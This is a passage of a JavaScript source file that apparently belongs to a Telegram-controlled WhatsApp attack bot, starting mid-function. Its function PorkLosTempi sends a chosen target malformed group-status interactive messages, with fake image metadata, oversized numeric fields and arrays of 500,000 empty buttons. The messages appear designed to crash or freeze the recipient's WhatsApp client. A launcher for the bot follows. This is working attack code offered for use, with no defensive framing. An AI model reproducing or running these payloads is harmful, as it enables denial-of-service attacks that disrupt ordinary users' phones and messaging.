mentionedJid: [target],
},
nativeFlowMessage: {
buttons: [
{
name: "catalog_message",
buttonParamsJson: "{}",
}
],
}
}
}, {
additionalNodes: [
{
tag: "biz",
attrs: { native_flow_name: "catalog_message" }
}
],
participant: true
});
}

async function PorkLosTempi(sock, target) {
  const CrBHitS = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
         header: {
        imageMessage: {
      url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
      mimetype: "image/jpeg",
      fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
      fileLength: 9999,
      height: 9999,
      width: 9999,
      mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
      fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
      directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
      mediaKeyTimestamp: "1776937541",
      jpegThumbnail: null,
      caption: "MakLoo¡!",
      scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
      scanLengths: [
        9999999999999999999,
        9999999999999999999,
        9999999999999999999,
        9999999999999999999
      ],
      midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
    },
  },
   body: {
   text: "MakLo¡!"
},
 nativeFlowMessage: {
 buttons: Array.from({ length: 500000 }, () => ({}))
}
}
}
}
};

const CrBMsG = generateWAMessageFromContent(target, CrBHitS, {});

await sock.relayMessage(target, CrBMsG.message, {
  messageId: CrBMsG.key.id
})

await sleep(1000);

const CrBLock = {
groupStatusMessageV2: { 
message: {
interactiveMessage: {
body: {
text: "MakLo(RcB)"
},
nativeFlowMessage: {
buttons: Array.from({ length: 500000 }, () => ({}))
},
},
},
},
};

const CrbLeg = generateWAMessageFromContent(target, CrBLock, {});

await sock.relayMessage(target, CrbLeg.message, {
messageId: CrbLeg.key.id
})
}

// --- Jalankan Bot --- //
(async () => {
  try {
    console.clear();

    currentMode = getMode();

    
    await startSesi();

    
    await bot.launch();

    process.once("SIGINT", () => bot.stop("SIGINT"));
    process.once("SIGTERM", () => bot.stop("SIGTERM"));

    console.log("✅ Bot Telegram launched");
    console.log("🟢 System ready");

  } catch (err) {
    console.error("❌ Failed to start:", err);

    setTimeout(() => {
      
      process.exit(1);
    }, 3000);
  }
})();